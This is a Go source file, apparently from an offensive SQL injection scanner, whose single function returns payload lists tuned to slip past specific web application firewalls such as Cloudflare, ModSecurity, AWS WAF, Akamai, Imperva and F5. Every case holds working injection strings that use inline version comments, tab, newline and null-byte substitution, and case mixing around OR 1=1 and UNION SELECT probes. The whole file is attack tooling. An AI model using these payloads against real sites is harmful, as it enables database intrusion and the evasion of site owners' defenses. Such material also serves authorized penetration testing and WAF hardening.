package sqliengine

// ============================================================
//  WAF BYPASS PAYLOADS FOR SQL INJECTION
// ============================================================

// The callers escape the payloads for the URL, so these hold the characters
// themselves: "%0a" would arrive as text, not as a line break.

// GetWAFBypassPayloads returns SQLi payloads specifically designed to bypass a detected WAF.
func GetWAFBypassPayloads(wafType string) []string {
	switch wafType {
	case "Cloudflare":
		return []string{
			// Cloudflare SQLi bypasses
			"'/*!50000OR*/'1'='1",
			"'\vOR\v'1'='1",
			"' OR/**/'1'='1",
			"'\tOR\t'1'='1",
			"' OR '1'='1",
			"'/**/union/**/select/**/null--",
			"-1'/*!50000UNION*//*!50000SELECT*/1,2,3--",
		}
	case "ModSecurity":
		return []string{
			// ModSecurity CRS bypasses
			"'/*!50000OR*/'1'='1",
			"'\nOR\n'1'='1",
			"'\rOR\r'1'='1",
			"' /*!OR*/ '1'='1",
			"'||'1'='1",
			"1'/*!50000UNION*//*!50000SELECT*/1,2,3--",
			"' union\n\tselect\n\t1,2,3--",
			"' AnD 1=1--",
		}
	case "AWS WAF", "AWS CloudFront":
		return []string{
			// AWS WAF bypasses
			"' OR '1'='1'\x00",
			"' OR '1'='1",
			"' oR '1'='1'--",
			"'/**/OR/**/1=1--",
			"' oR '1'='1",
			"-1' UnIoN SeLeCt 1,2,3--",
		}
	case "Akamai":
		return []string{
			// Akamai bypasses
			"' OR '1'='1",
			"'\toR\t'1'='1",
			"' /*!OR*/ '1'='1",
			"1'\n\rUNION\n\rSELECT\n\r1,2,3--",
			"'\x00OR\x00'1'='1",
		}
	case "Imperva (Incapsula)":
		return []string{
			// Imperva bypasses
			"'/**/OR/**/1=1--",
			"' /*!50000OR*/ '1'='1",
			"1'\vUNION\vSELECT\v1,2,3--",
			"'||1=1--",
			"' oR '1'='1",
		}
	case "F5 BIG-IP ASM":
		return []string{
			"'/**/OR/**/1=1--",
			"'\tOR\t'1'='1",
			"1' /*!UNION*/ /*!SELECT*/ 1,2,3--",
		}
	default:
		return []string{
			// Generic WAF bypass
			"'/**/OR/**/1=1--",
			"'\tOR\t'1'='1",
			"' /*!OR*/ '1'='1",
			"'\nOR\n'1'='1",
			"' oR '1'='1",
			"-1' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
		}
	}
}
